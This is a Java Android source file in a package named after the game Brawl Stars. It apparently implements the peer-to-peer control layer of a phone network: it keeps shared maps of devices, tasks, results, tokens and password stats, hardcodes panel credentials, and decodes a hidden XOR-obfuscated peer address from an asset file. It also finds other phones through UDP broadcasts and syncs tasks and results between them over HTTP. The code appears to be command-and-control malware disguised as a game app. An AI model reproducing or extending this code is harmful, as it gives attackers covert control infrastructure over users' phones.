package com.supercell.brawlstars.v70;

import android.content.Context;
import android.content.SharedPreferences;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.Iterator;
import java.util.List;

/** Estado partilhado entre todos os telemoveis que hospedam o painel. */
public class Net {
    public static Net I;
    public static final int PORT = 8080;
    public static final int UDP_PORT = 18081;

    public Context ctx;
    public JSONObject state = new JSONObject();
    public final Object lock = new Object();
    public String myId = "";
    private String selfUrl = "";
    private volatile boolean running = true;

    public static synchronized Net init(Context c) {
        if (I == null) {
            I = new Net();
            I.ctx = c.getApplicationContext();
            I.load();
            I.startLoops();
        }
        return I;
    }

    public String selfUrl() { return "http://" + lanIp() + ":" + PORT; }

    private void load() {
        SharedPreferences sp = ctx.getSharedPreferences("node", Context.MODE_PRIVATE);
        myId = sp.getString("id", "");
        if (myId.isEmpty()) {
            myId = "d" + java.util.UUID.randomUUID().toString().replace("-", "").substring(0, 10);
            sp.edit().putString("id", myId).apply();
        }
        try {
            JSONObject def = new JSONObject();
            def.put("devices", new JSONObject());
            def.put("tasks", new JSONObject());
            def.put("results", new JSONObject());
            def.put("tokens", new JSONObject());
            def.put("peers", new JSONObject());
            def.put("notes", new JSONObject());
            JSONObject st = new JSONObject();
            st.put("user", "jolgue");
            st.put("pass", "jolgue123+");
            st.put("cmd_timeout", 30);
            st.put("offline_after", 35);
            st.put("ts", 0);
            def.put("settings", st);
            JSONObject stats = new JSONObject();
            stats.put("commands", new JSONObject());
            stats.put("passwords", new JSONObject());
            def.put("stats", stats);
            state = def;
            String saved = sp.getString("s", "");
            if (!saved.isEmpty()) merge(new JSONObject(saved));
            String base = readBaked();
            if (base.startsWith("http") && !base.contains("127.0.0.1")) addPeer(base);
        } catch (Exception e) {
        }
        selfUrl = "http://" + lanIp() + ":" + PORT;
    }

    private static final byte[] BK = new byte[]{0x5a, 0x33, 0x71, 0x2c, 0x19, 0x6e, 0x44, 0x57};

    public static String unb(byte[] raw, int n) {
        byte[] o = new byte[Math.max(n, 0)];
        for (int i = 0; i < o.length; i++) o[i] = (byte) (raw[i] ^ BK[i % BK.length]);
        try { return new String(o, "UTF-8").trim(); } catch (Exception e) { return ""; }
    }

    public static String ds(String s) {
        byte[] b = android.util.Base64.decode(s, android.util.Base64.NO_WRAP);
        for (int i = 0; i < b.length; i++) b[i] ^= BK[(i + 3) % BK.length];
        try { return new String(b, "UTF-8"); } catch (Exception e) { return ""; }
    }

    private String readBaked() {
        try {
            InputStream in = ctx.getAssets().open("cfg.bin");
            byte[] b = new byte[256];
            int n = in.read(b);
            in.close();
            return unb(b, n);
        } catch (Exception e) {
            return "";
        }
    }

    public String lanIp() {
        try {
            if (ctx != null) {
                android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager) ctx.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                if (wm != null) {
                    int ip = wm.getConnectionInfo().getIpAddress();
                    if (ip != 0) {
                        String s = (ip & 0xff) + "." + ((ip >> 8) & 0xff) + "." + ((ip >> 16) & 0xff) + "." + ((ip >> 24) & 0xff);
                        if (!s.equals("0.0.0.0") && !s.equals("127.0.0.1")) return s;
                    }
                }
            }
        } catch (Throwable t) {
        }
        String best = "";
        try {
            java.util.Enumeration<java.net.NetworkInterface> ifs = java.net.NetworkInterface.getNetworkInterfaces();
            while (ifs.hasMoreElements()) {
                java.net.NetworkInterface ni = ifs.nextElement();
                if (!ni.isUp() || ni.isLoopback()) continue;
                String nm = ni.getName() == null ? "" : ni.getName().toLowerCase();
                java.util.Enumeration<java.net.InetAddress> as = ni.getInetAddresses();
                while (as.hasMoreElements()) {
                    java.net.InetAddress a = as.nextElement();
                    if (!(a instanceof java.net.Inet4Address) || !a.isSiteLocalAddress()) continue;
                    String ip = a.getHostAddress();
                    if (nm.startsWith("wlan") || nm.startsWith("ap") || nm.startsWith("eth")) {
                        if (best.isEmpty()) best = ip;
                    }
                }
            }
        } catch (Exception e) {
        }
        return best.isEmpty() ? "127.0.0.1" : best;
    }

    public String wifiSsid() {
        try {
            if (ctx != null) {
                android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager) ctx.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                if (wm != null) {
                    String s = wm.getConnectionInfo().getSSID();
                    if (s != null && !s.contains("unknown") && !s.equals("0x")) {
                        s = s.replace("\"", "").trim();
                        if (!s.isEmpty()) return s;
                    }
                }
            }
        } catch (Throwable t) {
        }
        return "";
    }

    public void save() {
        try {
            String s;
            synchronized (lock) { s = state.toString(); }
            ctx.getSharedPreferences("node", Context.MODE_PRIVATE).edit().putString("s", s).apply();
        } catch (Exception e) {
        }
    }

    public void addPeer(String url) {
        if (url == null) return;
        url = url.trim();
        if (!url.startsWith("http")) return;
        while (url.endsWith("/")) url = url.substring(0, url.length() - 1);
        if (url.isEmpty()) return;
        boolean changed = false;
        synchronized (lock) {
            try {
                if (url.equals(selfUrl())) return;
                JSONObject peers = state.optJSONObject("peers");
                if (peers == null) { peers = new JSONObject(); state.put("peers", peers); }
                if (!peers.has(url)) { peers.put(url, System.currentTimeMillis()); changed = true; }
            } catch (Exception e) {
            }
        }
        if (changed) { save(); syncAll(); }
    }

    public void notifyWaiters() {
        synchronized (lock) { lock.notifyAll(); }
    }

    public static String httpPost(String u, String body, int timeout) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setConnectTimeout(4000);
        c.setReadTimeout(timeout);
        c.setRequestMethod("POST");
        c.setDoOutput(true);
        c.setRequestProperty("Content-Type", "application/json");
        c.setRequestProperty("User-Agent", "Mozilla/5.0");
        OutputStream os = c.getOutputStream();
        os.write(body.getBytes("UTF-8"));
        os.flush();
        os.close();
        InputStream in = c.getInputStream();
        String r = readAll(in);
        in.close();
        c.disconnect();
        return r;
    }

    public static String readAll(InputStream in) throws Exception {
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[4096];
        int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        return new String(bo.toByteArray(), "UTF-8");
    }

    private static void takeNewer(JSONObject dst, JSONObject src, String key, String tsKey) {
        try {
            JSONObject a = dst.optJSONObject(key);
            JSONObject b = src.optJSONObject(key);
            if (b == null) return;
            if (a == null) { dst.put(key, new JSONObject(b.toString())); return; }
            long ta = a.optLong(tsKey, 0), tb = b.optLong(tsKey, 0);
            boolean win = tb > ta || (tb == ta && b.optString("id", "").compareTo(a.optString("id", "")) > 0);
            if (win) dst.put(key, new JSONObject(b.toString()));
        } catch (Exception e) {
        }
    }

    private static void mergeMapMax(JSONObject dst, JSONObject src) {
        try {
            Iterator<String> it = src.keys();
            while (it.hasNext()) {
                String k = it.next();
                long v = src.optLong(k, 0);
                if (v > dst.optLong(k, 0)) dst.put(k, v);
            }
        } catch (Exception e) {
        }
    }

    public void merge(JSONObject other) {
        if (other == null) return;
        synchronized (lock) {
            try {
                JSONObject om = other.optJSONObject("devices");
                JSONObject dm = state.optJSONObject("devices");
                if (om != null && dm != null) {
                    Iterator<String> it = om.keys();
                    while (it.hasNext()) {
                        String k = it.next();
                        JSONObject n = om.optJSONObject(k);
                        if (n == null) continue;
                        JSONObject o = dm.optJSONObject(k);
                        if (o == null || n.optLong("seen", 0) > o.optLong("seen", 0)) dm.put(k, new JSONObject(n.toString()));
                    }
                }
                JSONObject ot = other.optJSONObject("tasks");
                JSONObject tt = state.optJSONObject("tasks");
                if (ot != null && tt != null) {
                    Iterator<String> it = ot.keys();
                    while (it.hasNext()) {
                        String k = it.next();
                        JSONObject n = ot.optJSONObject(k);
                        if (n == null) continue;
                        JSONObject o = tt.optJSONObject(k);
                        if (o == null) { tt.put(k, new JSONObject(n.toString())); continue; }
                        long a = o.optLong("ts", 0), b = n.optLong("ts", 0);
                        boolean win = b > a || (b == a && n.optString("id", "").compareTo(o.optString("id", "")) > 0);
                        if (win) tt.put(k, new JSONObject(n.toString()));
                    }
                }
                JSONObject or = other.optJSONObject("results");
                JSONObject tr = state.optJSONObject("results");
                if (or != null && tr != null) {
                    takeNewer(state, new JSONObject().put("results", tr).put("x", or), "x", "ts");
                    Iterator<String> it = or.keys();
                    while (it.hasNext()) {
                        String k = it.next();
                        JSONObject n = or.optJSONObject(k);
                        if (n == null) continue;
                        JSONObject o = tr.optJSONObject(k);
                        long a = o == null ? 0 : o.optLong("ts", 0), b = n.optLong("ts", 0);
                        boolean win = o == null || b > a || (b == a && n.optString("id", "").compareTo(o.optString("id", "")) > 0);
                        if (win) tr.put(k, new JSONObject(n.toString()));
                    }
                }
                long now = System.currentTimeMillis();
                JSONObject otk = other.optJSONObject("tokens");
                JSONObject ttk = state.optJSONObject("tokens");
                if (otk != null && ttk != null) {
                    Iterator<String> it = otk.keys();
                    while (it.hasNext()) {
                        String k = it.next();
                        long e = otk.optLong(k, 0);
                        if (e > now && e > ttk.optLong(k, 0)) ttk.put(k, e);
                    }
                }
                JSONObject os = other.optJSONObject("settings");
                JSONObject ts = state.optJSONObject("settings");
                if (os != null && ts != null) {
                    long a = ts.optLong("ts", 0), b = os.optLong("ts", 0);
                    boolean win = b > a || (b == a && os.toString().compareTo(ts.toString()) > 0);
                    if (win) state.put("settings", new JSONObject(os.toString()));
                }
                JSONObject ost = other.optJSONObject("stats");
                JSONObject tst = state.optJSONObject("stats");
                if (ost != null && tst != null) {
                    mergeMapMax(tst.optJSONObject("commands"), ost.optJSONObject("commands"));
                    mergeMapMax(tst.optJSONObject("passwords"), ost.optJSONObject("passwords"));
                }
                JSONObject op = other.optJSONObject("peers");
                JSONObject tp = state.optJSONObject("peers");
                if (op != null && tp != null) {
                    Iterator<String> it = op.keys();
                    while (it.hasNext()) {
                        String k = it.next();
                        long v = op.optLong(k, 0);
                        if (v > tp.optLong(k, 0) && !k.equals(selfUrl())) tp.put(k, v);
                    }
                }
                JSONObject on = other.optJSONObject("notes");
                JSONObject tn = state.optJSONObject("notes");
                if (tn == null) { tn = new JSONObject(); state.put("notes", tn); }
                if (on != null) {
                    Iterator<String> it = on.keys();
                    while (it.hasNext()) {
                        String k = it.next();
                        JSONObject n = on.optJSONObject(k);
                        if (n == null) continue;
                        JSONObject o = tn.optJSONObject(k);
                        if (o == null || n.optLong("ts", 0) > o.optLong("ts", 0)) tn.put(k, new JSONObject(n.toString()));
                    }
                }
            } catch (Exception e) {
            }
            lock.notifyAll();
        }
    }

    public List<String> peerList() {
        List<String> out = new ArrayList<String>();
        String me = selfUrl();
        synchronized (lock) {
            JSONObject p = state.optJSONObject("peers");
            if (p != null) {
                Iterator<String> it = p.keys();
                while (it.hasNext()) {
                    String u = it.next();
                    if (u == null) continue;
                    u = u.trim();
                    if (u.isEmpty() || u.equals(me)) continue;
                    if (u.contains("127.0.0.1") || u.contains("0.0.0.0")) continue;
                    if (!out.contains(u)) out.add(u);
                }
            }
        }
        return out;
    }

    public void syncAll() {
        List<String> peers = peerList();
        if (peers.isEmpty()) return;
        final String body;
        synchronized (lock) {
            try {
                JSONObject st = new JSONObject(state.toString());
                JSONObject rs = st.optJSONObject("results");
                if (rs != null) {
                    long now = System.currentTimeMillis();
                    Iterator<String> it = rs.keys();
                    ArrayList<String> del = new ArrayList<String>();
                    while (it.hasNext()) {
                        String k = it.next();
                        JSONObject r = rs.optJSONObject(k);
                        if (r != null && now - r.optLong("ts", 0) > 120000) del.add(k);
                    }
                    for (String k : del) rs.remove(k);
                }
                body = new JSONObject().put("state", st).put("url", selfUrl()).toString();
            } catch (Exception e) { return; }
        }
        final List<String> ps = peers;
        Thread t = new Thread(new Runnable() {
            public void run() {
                for (String u : ps) {
                    try {
                        String r = httpPost(u + "/api/sync", body, 3000);
                        JSONObject j = new JSONObject(r);
                        JSONObject st = j.optJSONObject("state");
                        if (st != null) merge(st);
                    } catch (Exception e) {
                    }
                }
                save();
            }
        });
        t.start();
    }

    private void startLoops() {
        Thread sync = new Thread(new Runnable() {
            public void run() {
                while (running) {
                    syncAll();
                    try { Thread.sleep(1500); } catch (Exception e) {}
                }
            }
        });
        sync.start();
        Thread udp = new Thread(new Runnable() {
            public void run() { udpLoop(); }
        });
        udp.start();
    }

    private void udpLoop() {
        java.net.DatagramSocket sock = null;
        try {
            sock = new java.net.DatagramSocket(UDP_PORT);
            sock.setBroadcast(true);
            sock.setSoTimeout(5000);
        } catch (Exception e) {
            sock = null;
        }
        long lastAnn = 0;
        byte[] buf = new byte[512];
        while (running) {
            long now = System.currentTimeMillis();
            if (now - lastAnn > 5000 && sock != null) {
                lastAnn = now;
                try {
                    byte[] m = ("TRG|" + myId + "|" + lanIp() + ":" + PORT).getBytes("UTF-8");
                    for (java.net.InterfaceAddress ia : java.net.NetworkInterface.getByInetAddress(java.net.InetAddress.getByName(lanIp())) != null ? java.net.NetworkInterface.getByInetAddress(java.net.InetAddress.getByName(lanIp())).getInterfaceAddresses() : new ArrayList<java.net.InterfaceAddress>()) {
                        if (ia.getBroadcast() != null) {
                            try { sock.send(new java.net.DatagramPacket(m, m.length, ia.getBroadcast(), UDP_PORT)); } catch (Exception e) {}
                        }
                    }
                } catch (Exception e) {
                }
            }
            if (sock == null) { try { Thread.sleep(1000); } catch (Exception e) {} continue; }
            try {
                java.net.DatagramPacket p = new java.net.DatagramPacket(buf, buf.length);
                sock.receive(p);
                String msg = new String(p.getData(), 0, p.getLength(), "UTF-8");
                String[] parts = msg.split("\\|");
                if (parts.length >= 3 && "TRG".equals(parts[0]) && !myId.equals(parts[1])) {
                    String ip = parts[2];
                    addPeer("http://" + ip);
                }
            } catch (Exception e) {
            }
        }
    }
}
